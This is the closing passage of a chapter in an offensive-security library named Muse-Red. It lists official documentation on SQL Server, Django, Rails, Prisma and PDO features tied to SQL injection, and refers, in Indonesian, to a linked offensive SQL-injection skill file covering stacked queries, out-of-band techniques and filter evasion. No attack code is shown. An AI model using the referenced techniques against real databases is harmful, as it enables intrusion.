- Microsoft Learn — SQL Server documentation: `xp_cmdshell`, `sp_configure`, linked servers, `fn_my_permissions`, and data type precedence in UNION. https://learn.microsoft.com/en-us/sql/
- Django Documentation — Database access and raw SQL warnings for `extra()`, `RawSQL`, and `raw()`. https://docs.djangoproject.com/en/stable/topics/db/sql/
- Ruby on Rails Guides — Active Record Query Interface, including the SQL-injection notes on `order`, `where`, and `find_by_sql`. https://guides.rubyonrails.org/active_record_querying.html
- Prisma Documentation — Raw queries, `$queryRaw` vs `$queryRawUnsafe`, and `Prisma.raw`. https://www.prisma.io/docs/orm/prisma-client/queries/raw-sql
- PHP Manual — PDO prepared statements, emulation, and connection charset handling. https://www.php.net/manual/en/pdo.prepared-statements.php

Referensi lengkap untuk semua isi bab ini — kelima mesin secara mendalam, kueri bertumpuk, desain out-of-band per mesin, diagnosis filter dan tamper, konteks GraphQL dan JSON/XML, serta format pelaporan lengkap — adalah berkas skill yang ditautkan di bagian atas: [Arsenal/web/offensive-sqli/SKILL.md](../../../Arsenal/web/offensive-sqli/SKILL.md).

---
*Part of Muse-Red by adip (adiprmx) — the original library at github.com/adiprmx/Muse-Red. © 2026 adip, licensed under the Muse-Red License (MRL) v1.0.*
